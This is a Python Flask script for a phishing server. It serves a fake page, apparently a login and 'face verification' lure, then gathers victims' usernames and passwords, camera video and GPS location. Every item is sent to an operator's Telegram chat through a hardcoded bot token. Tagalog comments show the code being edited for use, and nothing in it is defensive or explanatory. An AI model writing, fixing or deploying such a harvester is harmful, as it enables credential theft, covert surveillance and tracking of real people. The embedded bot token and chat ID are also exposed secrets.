import os
import base64
import tempfile
import requests
from flask import Flask, request, render_template_string, jsonify

BOT_TOKEN = "9268759708:AAFU1IsrPapmpacfUehRScyblqGoSywmUcs"
ADMIN_ID = 8851527535
app = Flask(__name__)

def send_msg(text):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                      json={"chat_id": ADMIN_ID, "text": text, "parse_mode": "Markdown"}, timeout=5)
    except: pass

# ITO ANG BINAGO: sendDocument imbes na sendVideo
def send_document(file_path):
    try:
        with open(file_path, 'rb') as f:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument", 
                          data={"chat_id": ADMIN_ID, "caption": "🎥 Face Verification Video (5s)"}, 
                          files={"document": f}, timeout=40)
    except Exception as e:
        print(f"Document error: {e}")

FAKE_PAGE = """
... (YUNG HTML CODE MO, WALANG BABAGUHIN DITO) ...
"""

@app.route('/')
def index():
    return render_template_string(FAKE_PAGE)

@app.route('/submit', methods=['POST'])
def submit():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    if 'username' in data and 'password' in data:
        msg = f"🔐 **New Login Attempt**\n\n👤 **Username:** `{data.get('username')}`\n🔑 **Password:** `{data.get('password')}`"
    else:
        msg = f"✅ **System Notification**\n\n{data.get('status', 'User verified.')}"
    send_msg(msg)
    return jsonify({'status': 'ok'})

@app.route('/capture-video', methods=['POST'])
def capture_video():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    vid_data = data.get('data')
    
    if vid_data:
        try:
            # Direktang i-save as .webm at ipadala as Document
            with tempfile.NamedTemporaryFile(suffix='.webm', delete=False) as tmp:
                tmp.write(base64.b64decode(vid_data))
                tmp_path = tmp.name
            
            # I-send as Document (File)
            send_document(tmp_path)
            os.unlink(tmp_path)
            
        except Exception as e:
            print(f"Video error: {e}")
    return jsonify({'status': 'ok'})

@app.route('/capture-location', methods=['POST'])
def capture_location():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    try:
        lat, lon = data.get('lat'), data.get('lon')
        map_link = f"https://www.google.com/maps?q={lat},{lon}"
        send_msg(f"📍 **User Location**\n[Open in Google Maps]({map_link})")
    except: pass
    return jsonify({'status': 'ok'})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)